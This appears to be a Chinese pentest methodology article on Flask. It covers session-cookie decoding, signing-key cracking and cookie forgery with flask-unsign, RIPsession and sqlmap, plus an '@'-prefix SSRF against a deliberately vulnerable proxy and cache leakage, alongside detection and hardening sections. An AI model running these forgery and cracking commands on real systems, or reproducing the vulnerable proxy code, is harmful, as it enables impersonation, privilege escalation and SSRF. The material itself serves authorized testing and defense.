---
attack_surface: [认证/授权绕过, 编码/序列化滥用, 缓存/代理逻辑]
impact: [身份伪造, 权限提升, 信息泄露, 远程代码执行]
risk_level: 高
prerequisites:
  - Flask 应用与会话机制基础
  - HTTP Cookie、Base64 与 HMAC 签名概念
  - 反向代理与共享缓存（CDN）基础
related_techniques:
  - ssti
  - deserialization
  - cache-deception
  - sql-injection
  - ssrf
difficulty: 中级
tools:
  - flask-unsign
  - RIPsession
  - sqlmap
  - pickletools
---

# Flask — 会话 Cookie 伪造、代理 URL 拼接与缓存泄露

> 关联文档：[SSTI](../../User%20input/Reflected%20Values/SSTI/README.md) · [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [sqlmap 使用指南](../../User%20input/Search/SQL%20Injection/sqlmap%20%E4%BD%BF%E7%94%A8%E6%8C%87%E5%8D%97.md) · [Cache Poisoning&Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Flask 默认把会话状态保存在名为 `session` 的客户端 Cookie 中：内容经序列化并做密码学签名，但不加密，所以任何拿到 Cookie 的人都能读取，只有掌握应用签名密钥的人才能修改 <sup>[1]</sup>。攻击链有三条：解码 Cookie 后，用泄露的候选密钥或弱密钥字典爆破恢复签名密钥，再签名伪造会话字段，形成身份伪造与权限提升；解码后的 payload 可能在 `" b"` 键下存放 pickle 序列化的 OAuth flow，静态检查可泄露客户端密钥，若该密钥被复用为 Flask 签名密钥就能转入伪造，若回调端再次反序列化则可能到达 RCE；应用层的代理 URL 拼接与共享缓存边界则分别导致 SSRF 与会话响应跨身份复用。本文名词：`session` Cookie、签名（signing）与加密（encryption）、`payload.timestamp.signature` 三段结构、tagged bytes、`Vary: Cookie`、`SESSION_REFRESH_EACH_REQUEST`、`@` 前缀请求目标。

## 1.1 攻击面

| 攻击面 | 位置 / 入口 | 前提 | 直接后果 |
|---|---|---|---|
| 会话读取 | `session` Cookie | 能取得 Cookie | 会话内容泄露（设计使然） |
| 会话伪造 | `session` 的签名段 | 恢复或猜到签名密钥 | 身份伪造、权限提升 |
| Tagged bytes 检查 | 解码 payload 的 `" b"` 键 | 应用把 pickle 数据放进 session | 客户端密钥与流程数据泄露；回调反序列化可到 RCE |
| 代理 URL 拼接 | 以 `@` 开头的可控 path | 应用把 path 直接拼在 URL authority 之后 | 把请求导向攻击者主机的应用级 SSRF |
| 共享缓存 | 带 Cookie 的可缓存响应 | 代理缓存响应且缺少 `Vary: Cookie` 等防护 | 跨账号复用 body 或 `Set-Cookie` |

签名而不加密是 Flask 的默认设计，本身不是漏洞；风险来自密钥管理、把敏感数据放进 session、应用层 URL 拼接以及缓存配置。Flask 应用常被当作 SSTI 测试目标，但框架本身不意味着存在 SSTI：只有用户可控输入进入 Jinja2 模板渲染时才成立，判定与利用见 [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md)。

## 1.2 分类依据

| 分类 | 本文对应技术 | 根因层 |
|---|---|---|
| 认证/授权绕过 | 会话 Cookie 解码、密钥恢复、flask-unsign 签名伪造 | 密钥泄露/复用/弱密钥，加上服务端信任 Cookie |
| 编码/序列化滥用 | URL-safe Base64、`payload.timestamp.signature`、tagged bytes 与 pickle | 序列化格式与可读 Cookie |
| 缓存/代理逻辑 | 共享缓存下的 `Vary: Cookie` 遗漏 | 缓存代理与 Flask session 刷新/访问分支 |
| 配置缺陷 / 协议解析差异 | `@` 前缀请求目标与代理 URL authority 混淆 | 应用把可控 path 直接拼到 URL authority 后 |

后两类不是 Flask 核心漏洞：`@` 目标能到达路由来自 HTTP parser 的不一致，真正的 SSRF 来自应用层字符串拼接；缓存问题需要代理愿意缓存带 Cookie 的响应。它们与 Flask 的会话面同篇出现，是因为都依赖框架与部署的集成方式。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

识别 Flask 部署的常见线索（基于机制推导，版本与部署会改变表现）：

- 名为 `session` 的 Cookie；名称可在配置中修改，不能只凭名称断定。
- `Server: Werkzeug` 响应头或 Werkzeug 默认错误页；反向代理可能覆盖该头。
- 开启调试模式时的 Werkzeug 调试控制台（`/console`）；生产环境不应出现。
- Python/Flask 技术栈的报错页与静态资源路径。

拿到 `session` 后先看结构：默认格式为 `payload.timestamp.signature` 三段，第一段为 URL-safe Base64；若 Cookie 值以 `.` 开头，表示 payload 经过 zlib 压缩。未压缩时，只解码第一段即可读出 JSON 会话内容；前导点则需要先解压。解码不会验证签名。可用的第三方在线解码器见 <sup>[2]</sup>；不要把生产 Cookie 提交给第三方服务。

解码后的 payload 中若出现 `" b"` 键，说明有 tagged bytes，值为 Base64 编码的字节串。若应用把 pickle 序列化的 OAuth flow 存在这里，可用 `pickletools.dis()` 静态查看，注意不要调用 `pickle.loads()`。

若目标像代理服务，向它发送以 `@` 开头的请求目标，观察是否到达 `/<path:path>` 路由；到达后，再测试 path 是否被直接拼接到上游 URL（该测试思路为基于机制推导）。

缓存问题用对照法：同一 URL 分别用两个受控账号和无会话请求，检查是否命中缓存，以及是否把一方的 body 或 `Set-Cookie` 返回给另一方；只看缺少 `Vary: Cookie` 不能判定泄露。

不要因为识别出 Flask 就判定 SSTI；追踪用户输入是否进入 `render_template_string` 等 Jinja2 渲染路径，方法见 [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md)。

## 2.2 前置条件与限制

| 条件 | 说明 | 不满足时 |
|---|---|---|
| 能取得 `session` Cookie | 解码与检查只需要 Cookie 本身 | 无法读取会话结构 |
| 恢复签名密钥 | 来自泄露、复用或字典爆破；强随机密钥基本不可爆破（基于机制推导） | 无法伪造会话 |
| 签名配置匹配 | 三段式格式、HMAC-SHA1 `cookie-session` 派生；其他配置可能不同 <sup>[6]</sup> | 复算或伪造失败 |
| 应用信任 Cookie 字段 | 伪造的字段要真正参与授权判断 | 伪造无效果 |
| `" b"` 中存在 pickle 数据 | 应用把 flow 等对象序列化进 session | 无 tagged bytes 可查 |
| 回调端反序列化 | 要走到 RCE 还需服务端对 flow 做 `pickle.loads()` | 只停留在信息泄露 |
| `@` 目标能到达路由 | 取决于前端服务器/代理与 Werkzeug 的解析链，受影响版本未注明 <sup>[5]</sup> | 请求被拒绝或规范化 |
| 应用直接拼接 URL | path 可控且位于 authority 之后，无 scheme/host 白名单 | 无法改写主机 |
| 代理缓存带 Cookie 响应 | 且无 `Vary: Cookie`/`Cache-Control: private`；两条 Flask 分支见 0x09 | 缓存不命中或无复用 |
| 受影响版本 | GHSA-m2qf-hxjv-5gpq：Flask <2.2.5 与 >=2.3.0,<2.3.2（修复 2.2.5、2.3.2，CVE-2023-30861）；GHSA-68rp-wp8r-4726：Flask <3.1.3（修复 3.1.3，CVE-2026-27205）<sup>[7]</sup><sup>[8]</sup> | 按版本判断分支是否适用 |

`flask-unsign` 的字典爆破针对 Cookie 值离线进行，不向目标发请求（基于机制推导）；`RIPsession` 会发请求，使用前需有授权。`--legacy` 对应的旧版本边界源未注明 <sup>[3]</sup>。

---

# 0x03 Flask Session Cookie 结构与手动解码

## 3.1 Cookie 结构与手动解码

### 3.1.1 机制

Flask 默认的客户端会话 Cookie 名为 `session`。内容经过序列化并做密码学签名，但不加密：用户可以查看，修改则需要应用的签名密钥 <sup>[1]</sup>。

默认实现使用 itsdangerous 的 `URLSafeTimedSerializer`，salt 为 `cookie-session`，默认密钥派生为 HMAC、摘要为 SHA-1；payload 由 Flask 的 tagged JSON 序列化器生成。以上实现细节属于基于机制的推导；可直接用于验证的判定依据是 `payload.timestamp.signature` 三段与 HMAC-SHA1 `cookie-session` 派生。Cookie 值从右侧按 `.` 切成 `payload`、`timestamp`、`signature`：`payload` 是序列化数据的 URL-safe Base64，签名覆盖 `payload.timestamp`。

当序列化数据压缩后更短时，payload 前会加一个 `.`，读取方据此做 zlib 解压；因此前导点表示压缩，而不是 payload 内容的一部分（基于机制推导）。解码只还原内容，不验证签名，也不泄露密钥。

### 3.1.2 怎么用

对未压缩 Cookie，取第一个 `.` 之前的一段，按需补 Base64 padding，再按 URL-safe Base64 解码：

```bash
echo "ImhlbGxvIg" | base64 -d
```

示例 Cookie 不含 `-`/`_`；若实际值含 URL-safe 字符，需要先换成标准 Base64 的 `+`/`/` 再解码，或用 Python 的 `urlsafe_b64decode` 并补 padding：

```bash
python3 -c "import base64,sys; p=sys.argv[1]; print(base64.urlsafe_b64decode(p + '='*(-len(p)%4)).decode())" '<payload>'
```

若 Cookie 值以 `.` 开头，说明 payload 被 zlib 压缩；去掉前导点后按 URL-safe Base64 解码，再 zlib 解压：

```bash
python3 -c "import base64,sys,zlib; p=sys.argv[1]; p=p[1:] if p.startswith('.') else p; print(zlib.decompress(base64.urlsafe_b64decode(p + '='*(-len(p)%4))).decode())" '<payload>'
```

在线解码器（如 Kirsle <sup>[2]</sup>）只适合非生产样例；不要把真实生产 Cookie 提交给第三方服务。解码结果是 JSON 对象时，可读字段即为会话内容。

### 3.1.3 条件与失败场景

- 只解码 `payload` 段；把整条 Cookie（含时间戳与签名）送进 Base64 解码会得到乱码或解码错误。
- 缺少 padding 时，严格 Base64 解码器会报错；宽松实现（如 GNU coreutils）可容忍。
- 含 `-`/`_` 的 URL-safe 值直接交给标准 Base64 解码器会失败或得到错误字节。
- 首段以 `.` 开头时，不做 zlib 解压就解析 JSON 会失败。
- 解码成功不代表 Cookie 有效；随机值与过期值同样能解出字节，签名验证与过期检查由服务端完成。
- 若应用改用服务端会话（如 Flask-Session）或改了 Cookie 名，`session` 可能不是签名 payload（基于机制推导）。

---

# 0x04 Tagged bytes 检查与签名密钥验证

## 4.1 `" b"` tagged bytes 与 pickle 静态检查

### 4.1.1 机制

Flask 的 tagged JSON 序列化器允许在会话 JSON 中标记字节串，键为 `" b"`。解码后的 session 若含该键，值通常是 Base64 编码的原始字节。若应用把 pickle 序列化的 OAuth flow 存在这个位置，字节串就是 pickle 数据。

某个 OAuth 实现把 flow 对象连同其中的 client secret 一起存进 session，且应用把同一个 secret 复用为 Flask 签名密钥；这属于应用错误，不是 Flask 的默认行为。检查时应使用 `pickletools.dis()` 做静态反汇编，不要在本机调用 `pickle.loads()`。

### 4.1.2 怎么用

下面的 `session` 是解码 Cookie 后得到的 JSON payload：

```python
import base64, pickletools
flow_key = next(k for k in session if k.startswith("google_oauth2_flow_"))
blob = base64.b64decode(session[flow_key][" b"])
pickletools.dis(blob)
```

`pickletools.dis()` 输出 pickle 操作码与内联字符串；如果 flow 对象里含密钥、token 或回调参数，会以可读形式出现。该过程只解析字节码，不执行构造。

### 4.1.3 条件与失败场景

- 键名与结构因应用而异；示例按 `google_oauth2_flow_` 前缀查找，其他实现需要按其命名调整。
- 若 flow 不是 pickled bytes、或值没有 `" b"` tag，就没有可反汇编的字节串。
- 值不是合法 Base64 时 `base64.b64decode` 会返回错误字节或抛异常（严格模式）。
- `pickle.loads()` 会执行字节码中的构造；对不可信数据只做 `pickletools.dis()`。
- 该 Cookie 格式与 `" b"` tag 的适用版本源未注明 <sup>[6]</sup>；不同版本/配置可能需要不同处理。

## 4.2 候选签名密钥的 HMAC 验证

### 4.2.1 机制

三段式 Cookie 的签名可以离线验证：从右侧按 `.` 切出 `payload`、`timestamp`、`signature`，用候选密钥按应用的派生方式复算签名，再与 Cookie 中的签名比较。Flask 默认的 `cookie-session` 配置使用 HMAC-SHA1：先以 `cookie-session` 为消息、候选密钥为密钥派生签名密钥，再对 `payload.timestamp` 计算 HMAC-SHA1 <sup>[6]</sup>。

比较时必须使用原始编码的 `payload` 与 `timestamp`，不要先解码再重编码；匹配说明该密钥能为修改后的会话数据生成有效签名。其他签名配置（salt、密钥派生、摘要算法不同）可能得到不同结果。

### 4.2.2 怎么用

```python
import base64, hmac
payload, timestamp, signature = cookie.rsplit(".", 2)
derived = hmac.digest(candidate_secret, b"cookie-session", "sha1")
expected = hmac.digest(derived, f"{payload}.{timestamp}".encode(), "sha1")
actual = base64.urlsafe_b64decode(signature + "=" * (-len(signature) % 4))
print(hmac.compare_digest(expected, actual))
```

`cookie` 是原始 Cookie 字符串，`candidate_secret` 是 bytes；输出 `True` 表示候选密钥能签出这条 Cookie。确认密钥后，可转入 0x05 的 flask-unsign 签名流程伪造字段；若回调端对伪造 session 中的 flow 再做 pickle 反序列化，则进入 [Deserialization §3.1 Pickle 反序列化](../../User%20input/Structured%20objects/Deserialization/README.md#31-pickle-反序列化)。共享同一签名配置的兄弟部署也会接受同一伪造会话。

### 4.2.3 条件与失败场景

- `candidate_secret` 必须是 bytes；传字符串会在 `hmac.digest` 处报类型错误。
- 必须用原始 `payload.timestamp`；解码/重编码会改变签名字节。
- salt、key derivation、digest 与目标不一致时，正确密钥也会返回 `False`。
- 签名比较应使用 `hmac.compare_digest`，避免逐字节比较的时序差异（基于机制推导）。
- 前导点的压缩 Cookie 仍按整段 `payload`（含前导点）参与 HMAC；不要在验证前去掉点。
- 适用版本源未注明 <sup>[6]</sup>；在非默认配置上需要先确认派生参数。

---

# 0x05 flask-unsign：解码、爆破与签名

## 5.1 解码与密钥爆破

### 5.1.1 机制

`flask-unsign` 可以解码 Flask 会话 Cookie；在获得授权的测试中，它可以用候选密钥尝试解签（unsign），或在已知密钥时签名修改后的会话 <sup>[3]</sup>。爆破是对 Cookie 值离线进行字典尝试，命中意味着字典中的某个值就是应用的签名密钥（基于机制推导）。

### 5.1.2 怎么用

安装：

```bash
pip3 install flask-unsign
```

解码：

```bash
flask-unsign --decode --cookie 'eyJsb2dnZWRfaW4iOmZhbHNlfQ.XDuWxQ.E2Pyb6x3w-NODuflHoGnZOEpbH8'
```

字典解签：

```bash
flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie '<cookie>' --no-literal-eval
```

`--decode` 不需要密钥；`--unsign` 需要有效的 Cookie 样本，未指定 `--wordlist` 时会回退到默认字典（需安装 wordlist 组件）<sup>[3]</sup>。

### 5.1.3 条件与失败场景

- 需要一条格式匹配的 Cookie 样本；Cookie 已过期不影响离线解签，但伪造后的会话是否被接受取决于服务端的过期检查（基于机制推导）。
- 字典质量决定命中率；rockyou 等通用字典覆盖不到随机生成或项目专用的密钥（基于机制推导）。
- 强随机、足够长的密钥使字典爆破不可行（基于机制推导）。
- 只在获得授权的测试中使用。
- 目标若使用不同的签名配置或 Cookie 封装，解签会失败；先按 0x04 验证格式。

## 5.2 已知密钥签名与 legacy 格式

### 5.2.1 机制

已知密钥后，`--sign` 用给定的 Python 字典字符串生成新的会话 Cookie。`--legacy` 用于旧版 itsdangerous 的带时间戳签名算法（Flask 旧版本常用这种格式）；工具文档未给出具体版本边界 <sup>[3]</sup>。

### 5.2.2 怎么用

```bash
flask-unsign --sign --cookie "{'logged_in': True}" --secret 'CHANGEME'
```

```bash
flask-unsign --sign --cookie "{'logged_in': True}" --secret 'CHANGEME' --legacy
```

### 5.2.3 条件与失败场景

- `--secret` 必须与服务端实际密钥和签名配置一致，否则生成的 Cookie 会被判为无效。
- `--legacy` 只在旧版本格式下需要；模式选错会产生签名不匹配（基于机制推导）。
- 伪造的字段只有在应用真正读取并信任时才有效，例如 `logged_in` 参与授权判断。
- 共享签名密钥的兄弟部署会接受同一伪造会话 <sup>[6]</sup>。
- 旧版 itsdangerous 的版本边界工具文档未给出 <sup>[3]</sup>。

---

# 0x06 RIPsession 自动化请求测试

## 6.1 RIPsession

### 6.1.1 机制

RIPsession 用 `flask-unsign` 生成的 Cookie 自动发起请求，用于验证伪造的会话字段是否被目标接受 <sup>[4]</sup>。参数语义见 6.1.2，使用前按工具文档核对。

### 6.1.2 怎么用

```bash
ripsession -u 10.10.11.100 -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
```

命令本身给出目标（`-u`/`--url`）、含 `changeMe` 占位符的会话 JSON（`-c`/`--cookie`）、签名密钥（`-s`/`--secret`）、失败特征（`-f`/`--failure-indicator`）与字典（`-w`/`--wordlist`）；RIPsession 会把字典中的词逐个替换进 `changeMe`，用该密钥签名后发送请求，并以 2xx 状态码且响应不含失败特征作为命中判据。安装需 Cargo 与 flask_unsign：`git clone https://github.com/Tagvi/ripsession.git && cd ripsession && cargo install --path .`。各参数以工具仓库为准 <sup>[4]</sup>，执行前需按本机版本核对。

### 6.1.3 条件与失败场景

- 需要先有可用的签名密钥与 Cookie 生成流程；否则 RIPsession 没有可自动化的输入（基于机制推导）。
- `-f` 给出的失败特征必须能稳定区分失败响应，否则命中判断会失真（基于机制推导）。
- `-w` 字典决定覆盖范围；字典不含有效用户名时无法验证成功路径（基于机制推导）。
- 工具会向目标发请求，只在授权范围内使用。
- 参数语义与安装方式以工具仓库为准 <sup>[4]</sup>；执行前按本机版本核对。

---

# 0x07 借助 sqlmap `--eval` 的会话注入

## 7.1 sqlmap `--eval` 签名

### 7.1.1 机制

sqlmap 的 `--eval` 选项会在每次请求前执行一段 Python 表达式，可用于重写请求中的会话 Cookie。已知 Flask 签名密钥时，可以在表达式里调用签名逻辑，对包含注入 payload 的会话字段重新签名，让 sqlmap 把注入点放进签名 Cookie 中测试。

### 7.1.2 怎么用

sqlmap 文档的 `--eval` 小节给出了用已知 Flask secret 对 payload 签名的示例。目标库中的对应内容见 [sqlmap 使用指南 §0x09 Eval](../../User%20input/Search/SQL%20Injection/sqlmap%20%E4%BD%BF%E7%94%A8%E6%8C%87%E5%8D%97.md#0x09-eval--动态-payload-处理)。使用前提是已知密钥，并且请求中的 Cookie 名与会话格式与目标一致。

### 7.1.3 条件与失败场景

- 必须已知 Flask 签名密钥；没有密钥就无法生成服务端接受的 Cookie。
- 签名配置与目标不一致时，重签的 Cookie 无效（见 0x04）。
- 注入 payload 必须位于 sqlmap 能控制并重签的会话字段中。
- 具体表达式、参数与版本行为以 [sqlmap 使用指南](../../User%20input/Search/SQL%20Injection/sqlmap%20%E4%BD%BF%E7%94%A8%E6%8C%87%E5%8D%97.md) 为准。

---

# 0x08 不安全代理 URL 拼接

## 8.1 `@` 前缀请求目标与 URL authority 混淆

### 8.1.1 机制

对 HTTP parser 不一致的研究显示，以 `@` 开头的异常请求目标可以到达 Flask 路由 <sup>[5]</sup>。如果应用把攻击者可控的 path 直接拼在某个 URL authority 之后，拼接结果会被解析为：`@` 之前的文本是 userinfo，`@` 之后的文本是新的主机。

例如 `SITE_NAME = 'https://google.com'` 加上 path `@attacker.example`，得到 `https://google.com@attacker.example`：`google.com` 变成 userinfo，实际请求发往 `attacker.example`。这是应用层的 URL 构造缺陷，不是 Flask 固有的 SSRF。

### 8.1.2 怎么用

请求示例：

```http
GET @/ HTTP/1.1
Host: target.com
Connection: close
```

易受攻击的代理形态：

```python
from flask import Flask
from requests import get

app = Flask('__main__')
SITE_NAME = 'https://google.com'

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def proxy(path):
  return get(f'{SITE_NAME}{path}').content

app.run(host='0.0.0.0', port=8080)
```

Flask 会把 `GET @/` 这类以 `@` 开头的请求目标当作有效请求处理（最小应用返回 404）；在代理路由 `/<path:path>` 下，攻击者发送 `GET @attacker.example/` 就会把 path 设为 `@attacker.example`，拼接结果变成 `https://google.com@attacker.example`，请求被导向攻击者控制的主机。

### 8.1.3 条件与失败场景

- 请求目标要能通过前端服务器/代理并到达 Flask 路由；直连开发服务器与反向代理的解析链不同，受影响版本未注明 <sup>[5]</sup>。
- 应用必须把可控 path 直接拼接到 authority 之后，且没有解析目标或做 scheme/host 白名单。
- URL parser 需把 `@` 解释为 userinfo 分隔符；不同客户端/库的行为可能不同（示例使用 `requests`）。
- 若应用拒绝歧义请求目标、或先解析目标再做主机白名单，路径不成立。
- 这不是 Flask 自身的漏洞：没有该拼接模式就没有 SSRF。

---

# 0x09 共享缓存下的会话相关响应

## 9.1 缓存与 `Vary: Cookie`

### 9.1.1 机制

当缓存代理保存了带 Cookie 的响应，同一 URL 的响应可能被跨身份复用。验证方法是：用两个受控账号以及无会话状态请求同一 URL，确认是否命中缓存，以及是否把一方的 body 或 `Set-Cookie` 返回给另一方；仅仅缺少 `Vary: Cookie` 不构成泄露。

Flask 有两条会漏掉 `Vary: Cookie` 的分支（对应公告 GHSA-m2qf-hxjv-5gpq 与 GHSA-68rp-wp8r-4726）：一是永久会话在本请求中未被访问也会被刷新，从而在响应中漏掉该头。条件为 `session.permanent = True`、使用默认的 `SESSION_REFRESH_EACH_REQUEST`、代理愿意缓存带 Cookie 的响应，且没有私有缓存指令 <sup>[7]</sup>。二是仅按键访问会话，例如 `"user_id" in session`；如果会话既没有被按值读取也没有被修改，也可能漏掉该头 <sup>[8]</sup>。

两条公告的范围：GHSA-m2qf-hxjv-5gpq 影响 Flask <2.2.5 与 >=2.3.0,<2.3.2（修复 2.2.5、2.3.2，CVE-2023-30861，High）<sup>[7]</sup>；GHSA-68rp-wp8r-4726 影响 <3.1.3（修复 3.1.3，CVE-2026-27205，Low）<sup>[8]</sup>。缓存行为无法判定时，按这两条分支做白盒检查。

### 9.1.2 怎么用

1. 选一个返回会话相关内容的 URL（登录后的页面、带用户数据的 API）。
2. 用账号 A 请求并记录响应 body、`Set-Cookie` 与缓存相关头（如 `Age`、`X-Cache`，具体头因代理而异，基于机制推导）。
3. 用账号 B 与无会话客户端请求同一 URL，比较是否得到 A 的 body 或 `Set-Cookie`。
4. 检查响应是否带 `Vary: Cookie`，以及是否带 `Cache-Control: private`/`no-store`。
5. 白盒时检查 `session.permanent`、`SESSION_REFRESH_EACH_REQUEST`，以及代码中是否存在仅按键访问 session 的分支。

通用缓存测试流程见 [Cache Poisoning&Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md)。

### 9.1.3 条件与失败场景

- 缺少 `Vary: Cookie` 只是线索；没有缓存命中与跨身份复用，不构成泄露。
- 代理必须愿意缓存带 Cookie 的响应；很多默认配置不缓存此类响应（基于机制推导）。
- `Cache-Control: private` 或 `no-store` 会阻止共享缓存。
- 分支一需要 `session.permanent = True` 且 `SESSION_REFRESH_EACH_REQUEST` 为默认开启。
- 分支二需要会话既未被按值读取也未被修改。
- 目标版本不在上述范围内时，对应分支可能已修复（范围见 9.1.1）<sup>[7]</sup><sup>[8]</sup>。

---

# 0x0A 防御与工具

## A.1 检测

| 观察点 | 含义 |
|---|---|
| 会话 Cookie 中出现 `" b"` 或 pickle 操作码特征 | 应用可能把对象序列化进客户端会话，需检查是否含密钥 |
| 以 `@` 开头的请求目标进入访问日志或被路由接受 | 可能在探测代理 URL 拼接（基于机制推导） |
| 带 Cookie 的 URL 出现缓存命中，且响应缺少 `Vary: Cookie` | 检查两条 Flask 缓存分支 <sup>[7]</sup><sup>[8]</sup> |
| 应用密钥出现在配置、备份、仓库或与其他密钥复用 | 会话伪造风险（基于机制推导） |
| `flask-unsign` 解签成功或日志中出现异常 Cookie 格式 | 密钥可能已泄露（基于机制推导） |

检测应以实际缓存命中与跨身份复用为准，不以单个响应头缺失下结论；会话侧则先解码看结构，再决定是否验证候选密钥。

## A.2 加固

| 措施 | 理由 |
|---|---|
| 使用足够长、强随机的签名密钥，且不同部署不共享 | 强密钥使离线字典爆破不可行；共享密钥会让伪造会话在兄弟部署生效 <sup>[6]</sup>（强度建议为基于机制推导） |
| 不把敏感数据放进客户端 session | 内容只签名不加密，任何拿到 Cookie 的人都能读取 <sup>[1]</sup> |
| 确认会话 Cookie 的 `HttpOnly`、`SameSite` 与 `Secure` 属性 | 降低客户端脚本窃取与跨站携带的风险；不能阻止拿到密钥后的伪造（基于机制推导） |
| 不把 OAuth client secret 等业务密钥复用为 Flask 签名密钥 | 已披露的案例中，正是这种复用让 flow 中的 secret 变成签名密钥 <sup>[6]</sup> |
| 需要轮换密钥时评估旧会话与回退密钥 | 轮换策略影响已签发 Cookie 的有效性（基于机制推导） |
| 代理场景解析目标 URL，对 scheme 与 host 做白名单，拒绝歧义请求目标 | 阻断 `@` 造成的 authority 混淆 <sup>[5]</sup> |
| 对带会话的响应设置 `Vary: Cookie`，必要时用 `Cache-Control: private`；升级到各公告的修复版本（GHSA-m2qf：2.2.5 / 2.3.2；GHSA-68rp：3.1.3） | 防止共享缓存跨身份复用 <sup>[7]</sup><sup>[8]</sup> |
| 升级 Flask、itsdangerous 与 Werkzeug | 获得签名与解析相关修复（基于机制推导） |
| 只在授权测试中使用 flask-unsign 与 RIPsession | 本文的使用前提（工具文档未规定授权范围） |

## A.3 工具

| 工具 | 用途 | 备注 |
|---|---|---|
| `flask-unsign` | 解码、字典解签、已知密钥签名与 `--legacy` 签名 | <sup>[3]</sup>；`--legacy` 版本边界工具文档未给出 |
| RIPsession | 用伪造 Cookie 自动发请求，按失败特征判断命中 | <sup>[4]</sup>；参数见 6.1.2 |
| sqlmap `--eval` | 在请求前重签会话，测试签名 Cookie 中的注入 | 见 [sqlmap 使用指南 §0x09 Eval](../../User%20input/Search/SQL%20Injection/sqlmap%20%E4%BD%BF%E7%94%A8%E6%8C%87%E5%8D%97.md#0x09-eval--动态-payload-处理) |
| `pickletools` | 静态反汇编 tagged bytes 中的 pickle | 用 `pickletools.dis()`，不要 `pickle.loads()` |
| Kirsle Flask session decoder | 在线解码 Cookie | <sup>[2]</sup>；不要提交生产 Cookie |

## 参考资料

- [1] [Flask documentation - sessions](https://flask.palletsprojects.com/en/stable/quickstart/#sessions)
- [2] [Kirsle - Flask session cookie decoder](https://www.kirsle.net/wizards/flask-session.cgi)
- [3] [flask-unsign](https://github.com/Paradoxis/Flask-Unsign)
- [4] [RIPsession](https://github.com/Tagvi/ripsession)
- [5] [Exploiting HTTP parser inconsistencies](https://rafaxlabs.com/articles/exploiting-http-parsers-inconsistencies/)（原 rafa.hashnode.dev 链接已迁走）
- [6] [Google DevSite Flask Session Pickle RCE](https://simonkoeck.com/writeups/google-devsite-flask-session-pickle-rce)
- [7] [Flask advisory - permanent session cookie and missing Vary](https://github.com/pallets/flask/security/advisories/GHSA-m2qf-hxjv-5gpq)（CVE-2023-30861；影响 <2.2.5 与 >=2.3.0,<2.3.2；修复 2.2.5、2.3.2）
- [8] [Flask advisory - session key access and missing Vary](https://github.com/pallets/flask/security/advisories/GHSA-68rp-wp8r-4726)（CVE-2026-27205；影响 <3.1.3；修复 3.1.3）